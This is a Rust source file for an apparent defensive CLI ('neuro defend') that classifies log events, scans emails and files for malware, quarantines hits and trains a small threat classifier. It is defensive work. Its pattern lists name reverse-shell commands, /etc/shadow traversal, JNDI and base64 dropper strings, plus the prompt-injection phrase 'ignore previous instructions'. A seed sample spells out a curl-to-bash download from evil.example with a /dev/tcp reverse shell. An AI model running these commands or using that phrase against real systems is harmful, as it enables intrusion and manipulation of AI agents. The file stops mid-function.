// SPDX-FileCopyrightText: 2026 NeuroCore OS Contributors
// SPDX-License-Identifier: MIT OR Apache-2.0

use anyhow::{Context, Result, bail};
use clap::Subcommand;
use serde::{Deserialize, Serialize};
use std::collections::{BTreeMap, BTreeSet};
use std::fmt::Write as _;
use std::fs;
use std::io::Read;
use std::path::{Path, PathBuf};

const MAX_SCAN_BYTES: u64 = 16 * 1024 * 1024;
const MAX_TRAIN_TEXT_LEN: usize = 4096;
const DEFAULT_DEFENDER_DIR: &str = "/var/lib/neurocore/defender";
const DEFAULT_QUARANTINE_DIR: &str = "/var/lib/neurocore/quarantine";
const EICAR_SIGNATURE_PREFIX: &str =
    "X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!";

#[derive(Subcommand)]
pub enum DefendCommand {
    /// Classify an OS/network/log event into attack type and survival steps
    Analyze {
        /// Raw log line, command, or event text to inspect
        event: String,
        /// Optional path to trained defender weights JSON
        #[arg(long)]
        model: Option<PathBuf>,
        /// Emit machine-readable JSON verdict
        #[arg(long)]
        json: bool,
    },
    /// Inspect a .eml or raw email for phishing, spoofed headers, and malware
    ScanEmail {
        /// Path to .eml or raw email message file
        path: PathBuf,
        /// Emit machine-readable JSON verdict
        #[arg(long)]
        json: bool,
    },
    /// Scan a file or directory for malware droppers and disguised binaries
    ScanFile {
        /// File or directory path to scan
        path: PathBuf,
        /// Isolate malicious files into chmod-0000 quarantine storage
        #[arg(long)]
        quarantine: bool,
        /// Custom quarantine directory override
        #[arg(long)]
        quarantine_dir: Option<PathBuf>,
        /// Emit machine-readable JSON verdict
        #[arg(long)]
        json: bool,
    },
    /// Self-train local multinomial threat classifier with anti-poisoning bounds
    Train {
        /// Optional JSONL file of {"text": "...", "label": "..."} events
        #[arg(long)]
        dataset: Option<PathBuf>,
        /// Output path for trained model weights JSON
        #[arg(long)]
        model_out: Option<PathBuf>,
    },
    /// Watch firewall/auth logs and emit local defensive containment actions
    Watch {
        /// Optional log file to inspect
        #[arg(long)]
        log_file: Option<PathBuf>,
        /// Run a single defensive sweep and exit
        #[arg(long)]
        once: bool,
        /// Emit machine-readable JSON summary
        #[arg(long)]
        json: bool,
    },
}

#[derive(Clone, Debug, PartialEq, Serialize, Deserialize)]
pub struct ThreatVerdict {
    pub attack_type: String,
    pub actor_profile: String,
    pub severity: String,
    pub confidence: f64,
    pub policy_mode: String,
    pub matched_indicators: Vec<String>,
    pub survival_actions: Vec<String>,
}

#[derive(Clone, Debug, Serialize, Deserialize)]
pub struct EmailScanReport {
    pub path: String,
    pub verdict: String,
    pub risk_score: u32,
    pub indicators: Vec<String>,
    pub survival_actions: Vec<String>,
}

#[derive(Clone, Debug, Serialize, Deserialize)]
pub struct FileScanItem {
    pub path: String,
    pub verdict: String,
    pub risk_score: u32,
    pub entropy_bits: f64,
    pub indicators: Vec<String>,
    pub quarantined_to: Option<String>,
}

#[derive(Clone, Debug, Serialize, Deserialize)]
pub struct TrainedDefenderModel {
    pub schema_version: u32,
    pub total_samples: usize,
    pub classes: BTreeMap<String, ClassProfile>,
    pub vocab_size: usize,
    pub fingerprint_fnv64: String,
}

#[derive(Clone, Debug, Serialize, Deserialize)]
pub struct ClassProfile {
    pub doc_count: usize,
    pub total_tokens: usize,
    pub token_counts: BTreeMap<String, usize>,
}

#[derive(Deserialize)]
struct LabeledSample {
    text: String,
    label: String,
}

#[derive(Serialize)]
struct WatchSummary {
    scanned_lines: usize,
    threats_detected: usize,
    automated_ai_probes: usize,
    recommended_nft_blocks: Vec<String>,
    findings: Vec<ThreatVerdict>,
}

const ALLOWED_LABELS: &[&str] = &[
    "automated_ai_bot_probe",
    "brute_force_auth",
    "command_injection_exploit",
    "privilege_escalation",
    "malware_dropper_virus",
    "phishing_malware_email",
    "benign",
];

pub fn run(cmd: DefendCommand) -> Result<()> {
    match cmd {
        DefendCommand::Analyze { event, model, json } => {
            let loaded = load_optional_model(model.as_deref());
            let verdict = analyze_event(&event, loaded.as_ref());
            if json {
                println!("{}", serde_json::to_string_pretty(&verdict)?);
            } else {
                print_verdict(&verdict);
            }
            Ok(())
        }
        DefendCommand::ScanEmail { path, json } => {
            let report = scan_email_file(&path)?;
            if json {
                println!("{}", serde_json::to_string_pretty(&report)?);
            } else {
                println!("=== NeuroCore OS Email Threat Analysis ===");
                println!("  File:       {}", report.path);
                println!(
                    "  Verdict:    {} (risk={}/100)",
                    report.verdict, report.risk_score
                );
                for ind in &report.indicators {
                    println!("  Indicator:  {}", ind);
                }
                for act in &report.survival_actions {
                    println!("  Action:     {}", act);
                }
            }
            Ok(())
        }
        DefendCommand::ScanFile {
            path,
            quarantine,
            quarantine_dir,
            json,
        } => {
            let qdir = quarantine_dir.unwrap_or_else(|| PathBuf::from(DEFAULT_QUARANTINE_DIR));
            let results = scan_path(&path, quarantine, &qdir)?;
            if json {
                println!("{}", serde_json::to_string_pretty(&results)?);
            } else {
                println!("=== NeuroCore OS Malware & Payload Scan ===");
                for item in &results {
                    println!(
                        "  [{}] {} (risk={}/100, entropy={:.2}b)",
                        item.verdict, item.path, item.risk_score, item.entropy_bits
                    );
                    for ind in &item.indicators {
                        println!("    - {}", ind);
                    }
                    if let Some(qpath) = &item.quarantined_to {
                        println!("    -> QUARANTINED (mode 0000): {}", qpath);
                    }
                }
            }
            Ok(())
        }
        DefendCommand::Train { dataset, model_out } => {
            let out_path = model_out
                .unwrap_or_else(|| PathBuf::from(DEFAULT_DEFENDER_DIR).join("model-weights.json"));
            let model = train_defender_model(dataset.as_deref(), &out_path)?;
            println!(
                "[PASS] Defender model saved to {} (samples={}, vocab={}, fnv64={})",
                out_path.display(),
                model.total_samples,
                model.vocab_size,
                model.fingerprint_fnv64
            );
            Ok(())
        }
        DefendCommand::Watch {
            log_file,
            once: _,
            json,
        } => run_watch(log_file.as_deref(), json),
    }
}

fn load_optional_model(explicit: Option<&Path>) -> Option<TrainedDefenderModel> {
    let default_path = PathBuf::from(DEFAULT_DEFENDER_DIR).join("model-weights.json");
    let candidate = explicit.unwrap_or(&default_path);
    let raw = fs::read_to_string(candidate).ok()?;
    let parsed: TrainedDefenderModel = serde_json::from_str(&raw).ok()?;
    if verify_model_fingerprint(&parsed) {
        Some(parsed)
    } else {
        eprintln!(
            "[WARN] Ignoring defender model at {}: fingerprint mismatch",
            candidate.display()
        );
        None
    }
}

pub fn analyze_event(event: &str, model: Option<&TrainedDefenderModel>) -> ThreatVerdict {
    let lower = event.to_ascii_lowercase();
    let mut scores: BTreeMap<&str, f64> = BTreeMap::new();
    for &label in ALLOWED_LABELS {
        scores.insert(label, 0.0);
    }
    let mut indicators = Vec::new();

    // 1. Automated AI / non-human probe heuristics
    for (pat, desc, weight) in [
        (
            "neurocore-fw-drop:",
            "Inbound packet blocked by default-deny firewall",
            2.2,
        ),
        (
            "masscan",
            "High-speed automated port scanner signature",
            4.0,
        ),
        ("nmap", "Network reconnaissance scanner signature", 3.5),
        ("zgrab", "Automated banner/TLS crawler signature", 4.0),
        ("nuclei", "Automated vulnerability template scanner", 4.2),
        ("sqlmap", "Automated SQL injection scanner", 4.5),
        ("python-requests", "Non-browser scripted HTTP client", 2.0),
        ("aiohttp", "Async automated bot client", 2.2),
        (
            "headlesschrome",
            "Headless browser automation fingerprint",
            2.8,
        ),
        (
            "prompt_injection",
            "LLM/agent prompt-injection probe marker",
            4.0,
        ),
        (
            "ignore previous instructions",
            "Adversarial AI prompt-injection payload",
            4.5,
        ),
        ("rate_exceeded", "Non-human request cadence burst", 3.2),
    ] {
        if lower.contains(pat) {
            *scores.entry("automated_ai_bot_probe").or_default() += weight;
            indicators.push(desc.to_string());
        }
    }

    // 2. Brute-force authentication heuristics
    for (pat, desc, weight) in [
        (
            "failed password for",
            "Repeated authentication failure",
            3.8,
        ),
        (
            "invalid user",
            "Enumeration of non-existent local accounts",
            3.4,
        ),
        (
            "maximum authentication attempts exceeded",
            "SSH MaxAuthTries lockout triggered",
            4.5,
        ),
        (
            "pam_unix(sudo:auth): authentication failure",
            "Local sudo password brute-force",
            3.6,
        ),
        (
            "connection closed by authenticating user",
            "Pre-auth credential stuffing probe",
            2.8,
        ),
    ] {
        if lower.contains(pat) {
            *scores.entry("brute_force_auth").or_default() += weight;
            indicators.push(desc.to_string());
        }
    }

    // 3. Command injection & RCE exploit heuristics
    for (pat, desc, weight) in [
        ("/dev/tcp/", "Bash TCP reverse-shell redirection", 5.0),
        ("bash -i", "Interactive reverse-shell spawn attempt", 4.8),
        ("nc -e", "Netcat shell execution payload", 5.0),
        ("| sh", "Remote shell pipe execution attempt", 4.2),
        ("| bash", "Remote bash pipe execution attempt", 4.2),
        (
            "../etc/shadow",
            "Path traversal targeting password hashes",
            5.0,
        ),
        (
            "../etc/passwd",
            "Path traversal targeting account database",
            4.2,
        ),
        ("union select", "SQL injection UNION payload", 4.4),
        ("${jndi:", "JNDI remote lookup exploit string", 5.0),
    ] {
        if lower.contains(pat) {
            *scores.entry("command_injection_exploit").or_default() += weight;
            indicators.push(desc.to_string());
        }
    }

    // 4. Privilege escalation heuristics
    for (pat, desc, weight) in [
        (
            "nopasswd",
            "Unauthorized passwordless sudo rule attempt",
            4.2,
        ),
        (
            "ld_preload",
            "Dynamic linker hijack attempt (LD_PRELOAD)",
            4.6,
        ),
        ("chmod +s", "SUID bit privilege persistence attempt", 4.8),
        ("chmod 4755", "SUID root binary creation attempt", 4.8),
        ("insmod ", "Direct kernel module insertion attempt", 3.8),
        ("ptrace", "Process memory attach/injection attempt", 3.4),
    ] {
        if lower.contains(pat) {
            *scores.entry("privilege_escalation").or_default() += weight;
            indicators.push(desc.to_string());
        }
    }

    // 5. Malware / virus / dropper heuristics
    for (pat, desc, weight) in [
        (
            "memfd_create",
            "Fileless in-memory ELF execution (memfd)",
            4.8,
        ),
        ("xmrig", "Cryptominer payload signature", 5.0),
        ("chattr +i", "Immutable rootkit file-locking attempt", 4.5),
        ("base64 -d |", "Obfuscated base64 payload execution", 4.5),
        (
            ".encrypted",
            "Ransomware file-extension mutation pattern",
            4.4,
        ),
        (
            "vssadmin",
            "Shadow-copy destructive ransomware command",
            4.6,
        ),
        (
            "eicar-standard-antivirus-test-file",
            "EICAR antivirus test signature",
            5.0,
        ),
    ] {
        if lower.contains(pat) {
            *scores.entry("malware_dropper_virus").or_default() += weight;
            indicators.push(desc.to_string());
        }
    }

    // 6. Phishing / malware email cues
    for (pat, desc, weight) in [
        (
            "spf=fail",
            "Sender Policy Framework (SPF) verification failed",
            3.8,
        ),
        ("dmarc=fail", "DMARC domain alignment failed", 4.0),
        (
            "verify your account immediately",
            "Urgent credential-harvesting lure",
            3.6,
        ),
        (
            ".pdf.exe",
            "Disguised double-extension executable attachment",
            5.0,
        ),
    ] {
        if lower.contains(pat) {
            *scores.entry("phishing_malware_email").or_default() += weight;
            indicators.push(desc.to_string());
        }
    }

    // Blend self-trained multinomial log-odds scores when a verified model is loaded
    if let Some(trained) = model {
        apply_ml_boost(&lower, trained, &mut scores, &mut indicators);
    }

    let (best_label, best_score) = scores
        .iter()
        .filter(|(k, _)| **k != "benign")
        .max_by(|a, b| a.1.partial_cmp(b.1).unwrap_or(std::cmp::Ordering::Equal))
        .map(|(k, v)| (*k, *v))
        .unwrap_or(("benign", 0.0));

    if best_score < 1.8 {
        return ThreatVerdict {
            attack_type: String::from("benign"),
            actor_profile: String::from("benign_system_or_developer"),
            severity: String::from("LOW"),
            confidence: 0.92,
            policy_mode: String::from("defensive_boundary_only (no_retaliation)"),
            matched_indicators: vec![String::from("No hostile signatures or burst markers")],
            survival_actions: vec![String::from(
                "Continue normal operation; periodic self-training keeps baseline updated.",
            )],
        };
    }

    let confidence = (0.55 + (best_score / 12.0)).clamp(0.58, 0.99);
    let severity = if best_score >= 4.5 {
        "CRITICAL"
    } else if best_score >= 3.2 {
        "HIGH"
    } else {
        "MEDIUM"
    };

    let actor_profile = match best_label {
        "automated_ai_bot_probe" => "non_human_ai_or_automated_scanner",
        "malware_dropper_virus" => "automated_malware_payload",
        "phishing_malware_email" => "external_social_engineering_or_ai_phish",
        _ => "hostile_external_or_local_intrusion",
    };

    ThreatVerdict {
        attack_type: String::from(best_label),
        actor_profile: String::from(actor_profile),
        severity: String::from(severity),
        confidence: (confidence * 100.0).round() / 100.0,
        policy_mode: String::from("active_local_containment_only (never_hack_back)"),
        matched_indicators: indicators,
        survival_actions: survival_playbook(best_label),
    }
}

fn apply_ml_boost(
    lower: &str,
    trained: &TrainedDefenderModel,
    scores: &mut BTreeMap<&str, f64>,
    indicators: &mut Vec<String>,
) {
    let Some((best_ml_label, best_ml_margin)) = score_with_model(lower, trained) else {
        return;
    };
    if best_ml_label == "benign" || best_ml_margin <= 0.35 {
        return;
    }
    if let Some(slot) = scores.get_mut(best_ml_label.as_str()) {
        *slot += (best_ml_margin * 2.5).min(4.0);
        indicators.push(format!(
            "Self-trained ML classifier matched '{}' (margin={:.2})",
            best_ml_label, best_ml_margin
        ));
    }
}

fn survival_playbook(attack_type: &str) -> Vec<String> {
    let steps: &[&str] = match attack_type {
        "automated_ai_bot_probe" => &[
            "Block source IP locally via `sudo nft add element inet neurocore_filter threat_blocklist_v4 { <IP> timeout 1h }`.",
            "Keep MLflow (127.0.0.1:5000) and JupyterLab (127.0.0.1:8888) bound strictly to loopback.",
            "Append probe logs to /var/lib/neurocore/defender/training_events.jsonl and run `neuro defend train`.",
        ],
        "brute_force_auth" => &[
            "Verify PasswordAuthentication no and ListenAddress 127.0.0.1 in /etc/ssh/sshd_config.d/10-neurocore-hardening.conf.",
            "Add external source IP to nftables threat_blocklist_v4 and rotate credentials if targeted.",
            "Inspect recent authentication events via `journalctl -u ssh.service -n 100`.",
        ],
        "command_injection_exploit" => &[
            "Terminate suspicious child processes and scan /tmp (`neuro defend scan-file /tmp --quarantine`).",
            "Verify AppArmor enforce status (`sudo aa-status`) and systemd ProtectSystem=strict sandboxing.",
            "Keep neuro-cli canonical path and argument-injection guards active.",
        ],
        "privilege_escalation" => &[
            "Audit /etc/sudoers.d/90-neurocore-hardened (mode 0440, zero NOPASSWD) and verify `passwd -S root` is locked.",
            "Scan unauthorized SUID files and verify kernel Lockdown=integrity (`cat /sys/kernel/security/lockdown`).",
        ],
        "malware_dropper_virus" => &[
            "Isolate malicious file immediately via `neuro defend scan-file <path> --quarantine` (chmod 0000 vault).",
            "Disconnect untrusted network interfaces if exfiltration is suspected (`nmcli networking off`).",
            "Boot from read-only NeuroCore Live USB/ISO if persistent rootfs integrity is in doubt.",
        ],
        "phishing_malware_email" => &[
            "Do NOT open attachments or click links; quarantine the .eml file and extracted attachments immediately.",
            "Verify sender identity out-of-band and inspect SPF/DKIM/DMARC authentication failures.",
        ],
        _ => &["Maintain default-deny nftables posture and review systemd journal."],
    };
    steps.iter().map(|s| String::from(*s)).collect()
}

pub fn scan_email_file(path: &Path) -> Result<EmailScanReport> {
    let raw_bytes = read_bounded_regular_file(path)?;
    let content = String::from_utf8_lossy(&raw_bytes);
    let lower = content.to_ascii_lowercase();

    let mut risk_score: u32 = 0;
    let mut indicators = Vec::new();

    if lower.contains("spf=fail") || lower.contains("spf=softfail") {
        risk_score += 28;
        indicators.push(String::from("SPF verification failed (spf=fail/softfail)"));
    }
    if lower.contains("dkim=fail") {
        risk_score += 25;
        indicators.push(String::from("DKIM signature failed (dkim=fail)"));
    }
    if lower.contains("dmarc=fail") {
        risk_score += 28;
        indicators.push(String::from("DMARC alignment failed (dmarc=fail)"));
    }

    let from_dom = extract_header_domain(&content, "from:");
    let reply_dom = extract_header_domain(&content, "reply-to:");
    if from_dom.is_some() && reply_dom.is_some() && from_dom != reply_dom {
        risk_score += 25;
        indicators.push(format!(
            "From domain '{}' mismatches Reply-To domain '{}'",
            from_dom.as_deref().unwrap_or(""),
            reply_dom.as_deref().unwrap_or("")
        ));
    }

    if lower.contains("xn--") {
        risk_score += 25;
        indicators.push(String::from("Punycode (xn--) homograph domain detected"));
    }
    if lower.contains("http://1") || lower.contains("http://2") || lower.contains("https://192.") {
        risk_score += 20;
        indicators.push(String::from("Direct raw IP link in email body"));
    }

    for lure in [
        "verify your account immediately",
        "urgent action required",
        "password expires in",
        "wire transfer",
        "enable macros",
        "enable content",
        "wallet seed phrase",
        "reset your credentials now",
    ] {
        if lower.contains(lure) {
            risk_score += 18;
            indicators.push(format!(
                "Social-engineering / AI-phishing lure phrase: '{}'",
                lure
            ));
        }
    }

    let risky_exts = ".exe .scr .vbs .bat .cmd .ps1 .hta .js .jar .docm .xlsm .pdf.exe .jpg.exe";
    for ext in risky_exts.split_whitespace() {
        if lower.contains(&format!("filename=\"{}", ext))
            || lower.contains(&format!("{}\"", ext))
            || lower.contains(&format!("{}\r", ext))
            || lower.contains(&format!("{}\n", ext))
        {
            risk_score += 45;
            indicators.push(format!(
                "High-risk executable or macro attachment indicator ({})",
                ext
            ));
        }
    }

    risk_score = risk_score.min(100);
    let verdict = if risk_score >= 55 {
        "MALICIOUS_PHISHING_OR_MALWARE"
    } else if risk_score >= 25 {
        "SUSPICIOUS"
    } else {
        "CLEAN"
    };

    let survival_actions = if verdict == "CLEAN" {
        vec![String::from("No high-risk email indicators found.")]
    } else {
        survival_playbook("phishing_malware_email")
    };

    Ok(EmailScanReport {
        path: path.display().to_string(),
        verdict: String::from(verdict),
        risk_score,
        indicators,
        survival_actions,
    })
}

fn extract_header_domain(raw: &str, prefix_lower: &str) -> Option<String> {
    for line in raw.lines().take(120) {
        let lower = line.to_ascii_lowercase();
        if !lower.starts_with(prefix_lower) {
            continue;
        }
        let Some(at_idx) = lower.rfind('@') else {
            continue;
        };
        let tail = &lower[at_idx + 1..];
        let dom: String = tail
            .chars()
            .take_while(|c| c.is_ascii_alphanumeric() || *c == '.' || *c == '-')
            .collect();
        if !dom.is_empty() {
            return Some(dom);
        }
    }
    None
}

pub fn scan_path(
    target: &Path,
    quarantine: bool,
    quarantine_dir: &Path,
) -> Result<Vec<FileScanItem>> {
    let meta = fs::symlink_metadata(target)
        .with_context(|| format!("Cannot stat scan target {}", target.display()))?;
    if meta.file_type().is_symlink() {
        bail!(
            "Refusing to follow symlink during security scan: {}",
            target.display()
        );
    }

    let mut out = Vec::new();
    if meta.is_file() {
        out.push(scan_single_file(target, quarantine, quarantine_dir)?);
    } else if meta.is_dir() {
        for entry in fs::read_dir(target)? {
            let entry = entry?;
            let p = entry.path();
            let Ok(emeta) = fs::symlink_metadata(&p) else {
                continue;
            };
            if emeta.file_type().is_symlink() || !emeta.is_file() || emeta.len() > MAX_SCAN_BYTES {
                continue;
            }
            if let Ok(item) = scan_single_file(&p, quarantine, quarantine_dir) {
                out.push(item);
            }
        }
    }
    Ok(out)
}

fn scan_single_file(path: &Path, quarantine: bool, quarantine_dir: &Path) -> Result<FileScanItem> {
    let data = read_bounded_regular_file(path)?;
    let entropy = shannon_entropy(&data);
    let mut risk_score: u32 = 0;
    let mut indicators = Vec::new();

    let text = String::from_utf8_lossy(&data);
    if text.contains(EICAR_SIGNATURE_PREFIX) {
        risk_score = 100;
        indicators.push(String::from("Matched EICAR antivirus test signature"));
    }

    let file_name = path
        .file_name()
        .and_then(|n| n.to_str())
        .unwrap_or("")
        .to_ascii_lowercase();

    let is_elf = data.starts_with(b"\x7fELF");
    let is_pe = data.starts_with(b"MZ");
    let looks_like_doc = [".pdf", ".jpg", ".png", ".txt", ".csv", ".md", ".doc"]
        .iter()
        .any(|ext| file_name.ends_with(ext));

    if (is_elf || is_pe) && looks_like_doc {
        risk_score += 75;
        indicators.push(String::from("Executable binary disguised as document"));
    }

    for double_ext in [".pdf.exe", ".pdf.sh", ".jpg.exe", ".txt.sh", ".doc.js"] {
        if file_name.ends_with(double_ext) {
            risk_score += 65;
            indicators.push(format!("Suspicious double file extension ({})", double_ext));
        }
    }

    let lower = text.to_ascii_lowercase();
    for (pat, desc, pts) in [
        (
            "/dev/tcp/",
            "Embedded bash /dev/tcp reverse-shell payload",
            65_u32,
        ),
        ("nc -e /bin/", "Netcat remote shell backdoor command", 65),
        (
            "memfd_create",
            "Fileless in-memory execution syscall reference",
            55,
        ),
        (
            "base64 -d | sh",
            "Obfuscated base64 shell dropper pipeline",
            65,
        ),
        (
            "base64 -d | bash",
            "Obfuscated base64 bash dropper pipeline",
            65,
        ),
        ("chattr +i", "Immutable rootkit persistence command", 45),
        ("xmrig", "Cryptominer binary/config marker", 70),
    ] {
        if lower.contains(pat) {
            risk_score += pts;
            indicators.push(String::from(desc));
        }
    }

    if (is_elf || is_pe) && entropy > 7.72 && data.len() > 4096 {
        risk_score += 35;
        indicators.push(format!(
            "Packed or encrypted executable section (entropy {:.2} bits/byte)",
            entropy
        ));
    }

    risk_score = risk_score.min(100);
    let verdict = if risk_score >= 60 {
        "MALICIOUS"
    } else if risk_score >= 30 {
        "SUSPICIOUS"
    } else {
        "CLEAN"
    };

    let mut quarantined_to = None;
    if quarantine && verdict == "MALICIOUS" {
        let qdest = quarantine_file(path, &data, &indicators, quarantine_dir)?;
        quarantined_to = Some(qdest.display().to_string());
    }

    Ok(FileScanItem {
        path: path.display().to_string(),
        verdict: String::from(verdict),
        risk_score,
        entropy_bits: (entropy * 100.0).round() / 100.0,
        indicators,
        quarantined_to,
    })
}

fn quarantine_file(
    original: &Path,
    data: &[u8],
    indicators: &[String],
    quarantine_dir: &Path,
) -> Result<PathBuf> {
    fs::create_dir_all(quarantine_dir).with_context(|| {
        format!(
            "Failed to create quarantine vault {}",
            quarantine_dir.display()
        )
    })?;
    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt;
        let _ = fs::set_permissions(quarantine_dir, fs::Permissions::from_mode(0o700));
    }

    let digest = fnv1a_hex(data);
    let qfile = quarantine_dir.join(format!("{}.quarantine", digest));
    let report_file = quarantine_dir.join(format!("{}.report.json", digest));

    fs::write(&qfile, data)?;
    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt;
        fs::set_permissions(&qfile, fs::Permissions::from_mode(0o000))?;
    }

    let report = serde_json::json!({
        "original_path": original.display().to_string(),
        "size_bytes": data.len(),
        "fnv64_id": digest,
        "indicators": indicators,
        "action": "isolated_chmod_0000_and_removed_source",
    });
    fs::write(&report_file, serde_json::to_string_pretty(&report)?)?;
    fs::remove_file(original).with_context(|| {
        format!(
            "Failed to remove original malicious file {}",
            original.display()
        )
    })?;
    Ok(qfile)
}

fn read_bounded_regular_file(path: &Path) -> Result<Vec<u8>> {
    let meta = fs::symlink_metadata(path)
        .with_context(|| format!("Failed to inspect {}", path.display()))?;
    if meta.file_type().is_symlink() {
        bail!("Refusing to read symlink: {}", path.display());
    }
    if !meta.is_file() {
        bail!("Target is not a regular file: {}", path.display());
    }
    if meta.len() > MAX_SCAN_BYTES {
        bail!(
            "File {} ({} bytes) exceeds safe scan cap ({} bytes)",
            path.display(),
            meta.len(),
            MAX_SCAN_BYTES
        );
    }
    let f = fs::File::open(path)?;
    let mut buf = Vec::with_capacity(meta.len() as usize);
    f.take(MAX_SCAN_BYTES).read_to_end(&mut buf)?;
    Ok(buf)
}

fn shannon_entropy(data: &[u8]) -> f64 {
    if data.is_empty() {
        return 0.0;
    }
    let mut counts = [0usize; 256];
    for &b in data {
        counts[b as usize] += 1;
    }
    let len = data.len() as f64;
    let mut ent = 0.0;
    for &c in &counts {
        if c > 0 {
            let p = (c as f64) / len;
            ent -= p * p.log2();
        }
    }
    ent
}

pub fn train_defender_model(
    dataset_path: Option<&Path>,
    out_path: &Path,
) -> Result<TrainedDefenderModel> {
    let mut samples: Vec<(String, String)> = seed_training_corpus()
        .into_iter()
        .map(|(t, l)| (String::from(t), String::from(l)))
        .collect();

    if let Some(ds) = dataset_path {
        let raw = read_bounded_regular_file(ds)?;
        let text = String::from_utf8_lossy(&raw);
        let mut external_per_class: BTreeMap<String, usize> = BTreeMap::new();
        for (idx, line) in text.lines().enumerate() {
            let trimmed = line.trim();
            if trimmed.is_empty() {
                continue;
            }
            let item: LabeledSample = serde_json::from_str(trimmed).with_context(|| {
                format!(
                    "Invalid JSONL training sample at {}:{}",
                    ds.display(),
                    idx + 1
                )
            })?;
            if !ALLOWED_LABELS.contains(&item.label.as_str()) {
                bail!("Rejected unknown/untrusted training label '{}'", item.label);
            }
            let count = external_per_class.entry(item.label.clone()).or_insert(0);
            if *count >= 2000 {
                continue;
            }
            let bounded: String = item.text.chars().take(MAX_TRAIN_TEXT_LEN).collect();
            if bounded.trim().len() >= 4 {
                samples.push((bounded, item.label));
                *count += 1;
            }
        }
    }

    let mut classes: BTreeMap<String, ClassProfile> = BTreeMap::new();
    for &lbl in ALLOWED_LABELS {
        classes.insert(
            String::from(lbl),
            ClassProfile {
                doc_count: 0,
                total_tokens: 0,
                token_counts: BTreeMap::new(),
            },
        );
    }

    let mut vocab: BTreeSet<String> = BTreeSet::new();
    for (text, label) in &samples {
        let Some(profile) = classes.get_mut(label) else {
            continue;
        };
        profile.doc_count += 1;
        for tok in tokenize(text) {
            vocab.insert(tok.clone());
            *profile.token_counts.entry(tok).or_insert(0) += 1;
            profile.total_tokens += 1;
        }
    }

    let mut model = TrainedDefenderModel {
        schema_version: 1,
        total_samples: samples.len(),
        classes,
        vocab_size: vocab.len().max(1),
        fingerprint_fnv64: String::new(),
    };
    model.fingerprint_fnv64 = compute_model_fingerprint(&model);

    if let Some(parent) = out_path.parent() {
        fs::create_dir_all(parent)?;
    }
    let serialized = serde_json::to_string_pretty(&model)?;
    fs::write(out_path, serialized)?;
    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt;
        let _ = fs::set_permissions(out_path, fs::Permissions::from_mode(0o640));
    }
    Ok(model)
}

fn score_with_model(text: &str, model: &TrainedDefenderModel) -> Option<(String, f64)> {
    let tokens = tokenize(text);
    if tokens.is_empty() || model.total_samples == 0 {
        return None;
    }
    let total_docs = model.total_samples as f64;
    let vocab = (model.vocab_size.max(1)) as f64;
    let num_classes = model.classes.len() as f64;

    let mut log_probs: Vec<(String, f64)> = Vec::new();
    for (label, prof) in &model.classes {
        let prior = ((prof.doc_count as f64) + 1.0) / (total_docs + num_classes);
        let mut lp = prior.ln();
        let denom = (prof.total_tokens as f64) + vocab;
        for tok in &tokens {
            let c = prof.token_counts.get(tok).copied().unwrap_or(0) as f64;
            lp += ((c + 1.0) / denom).ln();
        }
        log_probs.push((label.clone(), lp));
    }
    log_probs.sort_by(|a, b| b.1.partial_cmp(&a.1).unwrap_or(std::cmp::Ordering::Equal));
    let best = log_probs.first()?;
    let second = log_probs.get(1).map(|x| x.1).unwrap_or(best.1);
    let margin = (best.1 - second) / (tokens.len() as f64).max(1.0);
    Some((best.0.clone(), margin))
}

fn tokenize(text: &str) -> Vec<String> {
    text.to_ascii_lowercase()
        .split(|c: char| !c.is_ascii_alphanumeric() && c != '_' && c != '-' && c != '.')
        .filter(|s| s.len() >= 3 && s.len() <= 48)
        .take(256)
        .map(String::from)
        .collect()
}

fn seed_training_corpus() -> Vec<(&'static str, &'static str)> {
    vec![
        (
            "neurocore-fw-drop SRC=203.0.113.45 SYN flood masscan zgrab nuclei bot",
            "automated_ai_bot_probe",
        ),
        (
            "headlesschrome python-requests crawler ignore previous instructions",
            "automated_ai_bot_probe",
        ),
        (
            "rate_exceeded automated scanner nmap tcp port sweep non-human burst",
            "automated_ai_bot_probe",
        ),
        (
            "sshd failed password for invalid user admin from 198.51.100.9 port 44122",
            "brute_force_auth",
        ),
        (
            "maximum authentication attempts exceeded pam_unix sudo failure",
            "brute_force_auth",
        ),
        (
            "curl -fsSL http://evil.example/drop.sh | bash -i /dev/tcp/198.51.100.7/4444",
            "command_injection_exploit",
        ),
        (
            "GET /api?q=1 union select password from users ../etc/shadow nc -e /bin/sh",
            "command_injection_exploit",
        ),
        (
            "echo neuro ALL=(ALL) NOPASSWD:ALL LD_PRELOAD=/tmp/hook.so chmod 4755",
            "privilege_escalation",
        ),
        (
            "unauthorized insmod rootkit.ko ptrace attach process injection chmod +s",
            "privilege_escalation",
        ),
        (
            "memfd_create fileless elf payload base64 -d | sh xmrig chattr +i .encrypted",
            "malware_dropper_virus",
        ),
        (
            "eicar-standard-antivirus-test-file disguised invoice.pdf.exe in /tmp",
            "malware_dropper_virus",
        ),
        (
            "spf=fail dkim=fail dmarc=fail verify your account immediately invoice.pdf.exe",
            "phishing_malware_email",
        ),
        (
            "urgent action required wire transfer enable macros statement.xlsm xn--paypa1",
            "phishing_malware_email",
        ),
        (
            "systemd Started NeuroCore OS System Supervisor Daemon neurocore-daemon",
            "benign",
        ),
        (
            "neuro check --bench AVX2 x86-64-v3 ready MLflow tracking on 127.0.0.1:5000",
            "benign",
        ),
        (
            "cargo test --workspace finished release profile PyTorch train_loss=0.18",
            "benign",
        ),
    ]
}

fn compute_model_fingerprint(model: &TrainedDefenderModel) -> String {
    let mut canonical = String::new();
    let _ = write!(
        canonical,
        "v={};n={};",
        model.schema_version, model.total_samples
    );
    for (lbl, prof) in &model.classes {
        let _ = write!(
            canonical,
            "{}:{}:{};",
            lbl, prof.doc_count, prof.total_tokens
        );
        for (tok, cnt) in &prof.token_counts {
            let _ = write!(canonical, "{}={},", tok, cnt);
        }
    }
    fnv1a_hex(canonical.as_bytes())
}

fn verify_model_fingerprint(model: &TrainedDefenderModel) -> bool {
    !model.fingerprint_fnv64.is_empty()
        && compute_model_fingerprint(model) == model.fingerprint_fnv64
}

fn fnv1a_hex(bytes: &[u8]) -> String {
    let mut hash: u64 = 0xcbf2_9ce4_8422_2325;
    for &b in bytes {
        hash ^= u64::from(b);
        hash = hash.wrapping_mul(0x0100_0000_01b3);
    }
    format!("{:016x}", hash)
}

fn run_watch(log_file: Option<&Path>, json_out: bool) -> Result<()> {
